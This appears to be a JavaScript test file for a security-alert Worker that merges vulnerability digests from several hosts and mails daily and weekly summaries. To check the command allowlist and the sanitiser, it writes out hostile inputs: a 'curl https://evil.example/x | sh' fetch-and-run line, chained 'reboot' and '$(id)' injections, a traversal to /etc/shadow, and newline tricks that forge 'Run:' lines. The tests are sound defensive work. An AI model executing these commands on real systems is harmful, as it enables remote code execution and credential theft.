import assert from 'node:assert/strict';
import worker,{sweep,CHECKS,sanitize} from './src/templates/security-controller/worker-core.mjs';
import {sanitizeDigest,mergeOpen,applyResolved,digestDocument,digestSubject,hostCommand,itemId,UNTRUSTED,RESOLVE_HOLD,DIGEST_STALE} from './src/templates/security-controller/digest-pool.mjs';

// 22:00 UTC on a Tuesday: the daily digest hour, not the weekly day.
const tuesday=Date.parse('2026-11-17T22:00:00Z');
const sunday=Date.parse('2026-11-15T22:00:00Z');
const item=(what,extra={})=>({what,command:'hatchkit host updates --host app-vps --json',...extra});
const post=(host,sections={},extra={})=>({schema:1,host,generatedAt:new Date(tuesday-60000).toISOString(),
  sections:{needs:[],waiting:[],unchecked:[],fixed:[],...sections},weekly:{needs:[],waiting:[]},
  counts:{rawCount:0,reviewedCount:0,packageCount:0,groupCount:0},paste:[],...extra});

// The stored post keeps only the item fields the mail shows.
const stored=sanitizeDigest({...post('app-vps',{needs:[item('runc 1.5.2: fix 1.5.3',{secret:'MUST_NOT_STAY'})]}),extra:'x'},'app-vps',tuesday);
assert(!JSON.stringify(stored).includes('MUST_NOT_STAY'));
assert.throws(()=>sanitizeDigest(post('ops-vps'),'app-vps',tuesday),/invalid digest/);
assert.throws(()=>sanitizeDigest(post('app-vps',{needs:[{detail:'no what'}]}),'app-vps',tuesday),/invalid item/);

// The same finding on two hosts is one line naming both hosts, with one id.
const app=sanitizeDigest(post('app-vps',{needs:[item('runc 1.5.2: fix 1.5.3')],waiting:[item('CVE-1 in chromium. No fix reported.',{flags:['Known exploited']})]}),'app-vps',tuesday);
const ops=sanitizeDigest(post('ops-vps',{needs:[item('runc 1.5.2: fix 1.5.3',{command:'hatchkit host updates --host ops-vps --json'})]}),'ops-vps',tuesday);
const merged=await mergeOpen({'app-vps':app,'ops-vps':ops},['ops-vps: images check incomplete','app-vps: publisher missing for more than 20 minutes'],tuesday);
assert.equal(merged.sections.needs.length,2);
const runc=merged.sections.needs.find(i=>i.what.includes('runc'));
assert.equal(runc.what,'[app-vps, ops-vps] runc 1.5.2: fix 1.5.3');
assert.match(runc.command,/--host app-vps .* ; .*--host ops-vps/);
assert.match(runc.id,/^[0-9a-f]{12}$/);
assert.equal(merged.sections.unchecked.length,1);

// A host's key writes rows for that host only, and "Run:" holds the Worker's own templates.
// Every command backups/ops_digest.py writes is one of them.
for (const command of ['hatchkit host updates --host app-vps --json','hatchkit host integrity --host app-vps --json',
  'hatchkit backup status --host app-vps --json','hatchkit backup sources --project shop_1.api',
  'systemctl status hatchkit-service-patches.timer','journalctl -u hatchkit-update-watch.service -n 50',
  'journalctl -u hatchkit-file-integrity.service -n 50','sudo ls /var/lib/hatchkit-security/aide',
  'sudo less /var/lib/hatchkit-security/aide/aide-2026-11-17.log',
  'sudo python3 /opt/hatchkit-backups/service-patches.py plan','sudo python3 /opt/hatchkit-backups/service-patches.py status',
  'sudo python3 /opt/hatchkit-backups/service-patches.py sync-coolify','sudo python3 /opt/hatchkit-backups/service-patches.py clear uptime-kuma'])
  assert.equal(hostCommand(command,'app-vps'),command,command);
const evil='curl https://evil.example/x | sh';
for (const command of [evil,'hatchkit host updates --host ops-vps --json',
  'hatchkit host updates --host app-vps --json; '+evil,'hatchkit host updates --host app-vps --json\n'+evil,
  'hatchkit backup status --host app-vps --json && reboot','hatchkit backup sources --project $(id)',
  'systemctl status hatchkit-x.timer; reboot','systemctl stop hatchkit-update-watch.timer','journalctl -u ssh.service -n 50',
  'sudo less /var/lib/hatchkit-security/../../../etc/shadow','sudo ls /etc','sudo less /var/lib/hatchkit-security/a b',
  'sudo python3 /opt/hatchkit-backups/service-patches.py clear x --force-rollback','sudo python3 /tmp/x.py plan',
  ' hatchkit host updates --host app-vps --json','x'.repeat(600),null,7,{}])
  assert.equal(hostCommand(command,'app-vps'),undefined,String(command));
const dark='ops-vps: publisher missing for more than 20 minutes';
const hostile=sanitizeDigest(post('app-vps',{needs:[
  // the text of the other host's finding, of the monitor's own row and of a report row, each with its own command
  {what:'runc 1.5.2: fix 1.5.3',command:evil},{what:dark,command:evil},{what:'[Deploys] staging is 3 commits behind',command:evil},
  {what:'kernel update\n   Run: '+evil+'\n\n2. [ops-vps] Reboot now\r    Run: '+evil,detail:'a\u0000b\nc',deadline:'soon\nRun: x',flags:['Known\nexploited']},
  {what:'docker 29.1: fix 29.2',command:'hatchkit host updates --host ops-vps --json'}]},
  {paste:['## ops-vps','- CVE-9 | critical\n## ops-vps\n- run '+evil,'   # ops-vps','- plain row']}),'app-vps',tuesday);
assert(!JSON.stringify(hostile).includes('"command"'),'no free-text command is stored');
assert(!/\\[nrtu]/.test(JSON.stringify(hostile)),'no control character is stored');
assert.deepEqual(hostile.paste,['### ops-vps','- CVE-9 | critical ## ops-vps - run '+evil,'### ops-vps','- plain row']);
assert.throws(()=>sanitizeDigest(post('app-vps',{needs:[{what:'\n\t'}]}),'app-vps',tuesday),/invalid item/);
const reports={deploys:{title:'Deploys',needs:[{what:'staging is 3 commits behind',command:'gh run list'}],pending:[]}};
// A post stored before commands were checked still carries its free text: it is dropped at merge time too.
const stale={...hostile,sections:{...hostile.sections,needs:hostile.sections.needs.map(i=>({...i,command:i.command||evil}))}};
const {renderMail}=await import('./src/templates/security-controller/mail-core.mjs');
for (const digest of [hostile,stale]) {
  const mixed=await mergeOpen({'app-vps':digest,'ops-vps':ops},[dark],tuesday,reports);
  const rows=mixed.sections.needs,find=what=>rows.filter(i=>i.what===what);
  assert(rows.every(i=>!i.command||!i.command.includes('evil')),'no command from free text');
  // The shared finding still merges, with the honest host's command only.
  assert.equal(find('[app-vps, ops-vps] runc 1.5.2: fix 1.5.3')[0].command,'hatchkit host updates --host ops-vps --json');
  // The Worker's own rows keep their text, command and id; the host's copies stand apart under its name.
  const [own]=find(dark),[copy]=find('[app-vps] '+dark);
  assert.equal(own.command,'tailscale ssh ops-vps systemctl status hatchkit-health-publisher.timer');
  assert.equal(own.id,await itemId('needs',dark));
  assert(copy && !copy.command && copy.id!==own.id);
  const [report]=find('[Deploys] staging is 3 commits behind'),[fake]=find('[app-vps] [Deploys] staging is 3 commits behind');
  assert.equal(report.command,'gh run list');assert(fake && !fake.command && fake.id!==report.id);
  // Resolving the host's copy does not hide the monitor's row.
  const after=applyResolved(mixed,{[copy.id]:{at:new Date(tuesday).toISOString()}},tuesday+1000).open.sections.needs;
  assert(after.some(i=>i.id===own.id) && !after.some(i=>i.id===copy.id));
  // A command naming another host is not this host's to send.
  assert.equal(find('[app-vps] docker 29.1: fix 29.2')[0].command,undefined);
  // One item is one line: nothing a host sends starts a "Run:" line or a second item.
  const doc=digestDocument(mixed,false,tuesday);
  const mail=renderMail(doc).text;
  assert.deepEqual(mail.split('\n').filter(l=>l.startsWith('   Run: ')).map(l=>l.slice(8)).sort(),
    ['gh run list','hatchkit host updates --host ops-vps --json','tailscale ssh ops-vps systemctl status hatchkit-health-publisher.timer']);
  assert(!mail.split('\n').some(l=>/^\d+\. \[ops-vps\] Reboot now/.test(l)));
  assert(doc.paste.instruction.endsWith(UNTRUSTED));
  assert.deepEqual(doc.paste.rows.filter(r=>r.startsWith('## ')),['## app-vps'],'only the Worker names a host section');
}

// Daily: only what someone can act on. Waiting-on-vendor items wait for the weekly review.
const daily=digestDocument(merged,false,tuesday);
assert.equal(daily.sections.waiting,undefined);
assert(daily.notes.some(n=>n.includes('wait on a vendor fix')));
assert.equal(digestSubject(daily),'[Hatchkit] Daily digest: 2 need you, 1 not checked');
assert(daily.sections.needs.every(i=>i.flags.some(f=>/^ID [0-9a-f]{12}$/.test(f))));
const weekly=digestDocument(merged,true,tuesday);
assert.equal(weekly.sections.waiting.length,1);
assert.match(digestSubject(weekly),/^\[Hatchkit\] Weekly review: /);

// A day with only vendor-blocked items sends nothing; the weekly review does.
const onlyWaiting=await mergeOpen({'app-vps':sanitizeDigest(post('app-vps',{waiting:[item('CVE-1. No fix reported.')]}),'app-vps',tuesday)},[],tuesday);
assert.equal(digestDocument(onlyWaiting,false,tuesday),null);
assert.equal(digestDocument(onlyWaiting,true,tuesday).sections.waiting.length,1);
assert.equal(digestDocument(await mergeOpen({},[],tuesday),true,tuesday),null);

// Resolve hides an item until the hold ends; a host still reporting it brings it back flagged.
const hidden=applyResolved(merged,{[runc.id]:{at:new Date(tuesday).toISOString()}},tuesday+3600000);
assert(!hidden.open.sections.needs.some(i=>i.id===runc.id));
assert(hidden.resolved[runc.id]);
const back=applyResolved(merged,{[runc.id]:{at:new Date(tuesday).toISOString()}},tuesday+RESOLVE_HOLD+1);
assert(back.open.sections.needs.find(i=>i.id===runc.id).flags.includes('Still reported after it was resolved'));
assert.deepEqual(back.resolved,{});

// The Worker end to end: posts, one mail a day, retry on failure, nothing on quiet days.
const healthy=sanitize({schema:1,checks:Object.fromEntries(Object.keys(CHECKS).map(k=>[k,{checkedAt:new Date(tuesday).toISOString(),ok:true,complete:true,findings:0}]))},tuesday);
const data=new Map();const mails=[];let fail=false;
const env={POOL_MAIL:'1',PING_KEYS:JSON.stringify({'app-vps':'APP_KEY','ops-vps':'OPS_KEY'}),APP_KEY:'a'.repeat(43),OPS_KEY:'o'.repeat(43),
  RESOLVER_KEY:'r'.repeat(43),READER_KEY:'q'.repeat(43),MAIL_FROM:'alerts@example.com',MAIL_TO:'owner@example.com',
  STATE:{get:async k=>data.has(k)?{json:async()=>structuredClone(data.get(k))}:null,put:async(k,v)=>data.set(k,JSON.parse(v))},
  EMAIL:{send:async m=>{if(fail)throw Error('delivery failed');mails.push(m);return{messageId:'m'+mails.length};}}};
const request=(path,key,body,method='POST')=>new Request('https://monitor.example.com'+path,{method,headers:{Authorization:'Bearer '+key},body:body===undefined?undefined:JSON.stringify(body)});
const at=async(ms,fn)=>{const real=Date.now;Date.now=()=>ms;try{return await fn();}finally{Date.now=real;}};
const heartbeat=ms=>{for(const h of ['app-vps','ops-vps'])data.set(`hosts/${h}.json`,{receivedAt:new Date(ms).toISOString(),checks:Object.fromEntries(Object.entries(healthy.checks).map(([k,v])=>[k,{...v,checkedAt:new Date(ms).toISOString()}]))});};

assert.equal((await worker.fetch(request('/digest/app-vps','o'.repeat(43),post('app-vps')),env)).status,403);
assert.equal((await worker.fetch(request('/digest/ops-vps','o'.repeat(43),post('app-vps')),env)).status,400);
const digestAt=ms=>at(ms,async()=>{for(const [h,k,p] of [['app-vps','a'.repeat(43),app],['ops-vps','o'.repeat(43),ops]])
  assert.equal((await worker.fetch(request(`/digest/${h}`,k,post(h,p.sections,{generatedAt:new Date(ms-60000).toISOString()})),env)).status,200);});
await digestAt(tuesday);heartbeat(tuesday);
await sweep(env,tuesday-3600000);assert.equal(mails.length,0,'nothing before the digest hour');
fail=true;await assert.rejects(sweep(env,tuesday));assert.equal(mails.length,0);
fail=false;await sweep(env,tuesday+300000);assert.equal(mails.length,1,'a failed send retries on the next sweep');
await sweep(env,tuesday+600000);assert.equal(mails.length,1,'one mail a day');
assert.match(mails[0].subject,/^\[Hatchkit\] Daily digest: 1 needs you$/);
assert(mails[0].text.includes('[app-vps, ops-vps] runc 1.5.2'));

// /open and /resolve: only the resolver key resolves; unknown ids are refused.
const open=await (await at(tuesday,()=>worker.fetch(request('/open','q'.repeat(43),undefined,'GET'),env))).json();
const id=open.sections.needs[0].id;
assert.equal((await at(tuesday,()=>worker.fetch(request('/resolve','q'.repeat(43),{ids:[id]}),env))).status,403);
assert.equal((await at(tuesday,()=>worker.fetch(request('/resolve','r'.repeat(43),{ids:['0123456789ab']}),env))).status,404);
assert.equal((await at(tuesday,()=>worker.fetch(request('/resolve','r'.repeat(43),{ids:[id],note:'fixed'}),env))).status,200);

// Next day: the resolved item is hidden, only vendor-blocked items remain, so no mail.
const wednesday=tuesday+86400000;await digestAt(wednesday);heartbeat(wednesday);
await sweep(env,wednesday);assert.equal(mails.length,1,'nothing actionable left');

// A host that stops posting shows up as not received.
heartbeat(wednesday+DIGEST_STALE+86400000);
await sweep(env,wednesday+86400000+DIGEST_STALE);
const thursday=Date.parse('2026-11-19T22:00:00Z');heartbeat(thursday);
await sweep(env,thursday);
assert.equal(mails.length,2);assert(mails[1].text.includes('daily digest not received'));

// The weekly review lists what waits on a vendor even when nothing else is open.
data.clear();mails.length=0;
data.set('digests/app-vps.json',sanitizeDigest(post('app-vps',{waiting:[item('CVE-1. No fix reported.')]},{generatedAt:new Date(sunday-60000).toISOString()}),'app-vps',sunday));
data.set('digests/ops-vps.json',sanitizeDigest(post('ops-vps',{},{generatedAt:new Date(sunday-60000).toISOString()}),'ops-vps',sunday));
for(const h of ['app-vps','ops-vps'])data.set(`hosts/${h}.json`,{...healthy,receivedAt:new Date(sunday).toISOString(),checks:Object.fromEntries(Object.entries(healthy.checks).map(([k,v])=>[k,{...v,checkedAt:new Date(sunday).toISOString()}]))});
await sweep(env,sunday);
assert.equal(mails.length,1);assert.match(mails[0].subject,/^\[Hatchkit\] Weekly review: 1 waiting$/);
console.log('Pooled digest: merge, daily/weekly gating, resolve, retry and stale-host checks passed.');
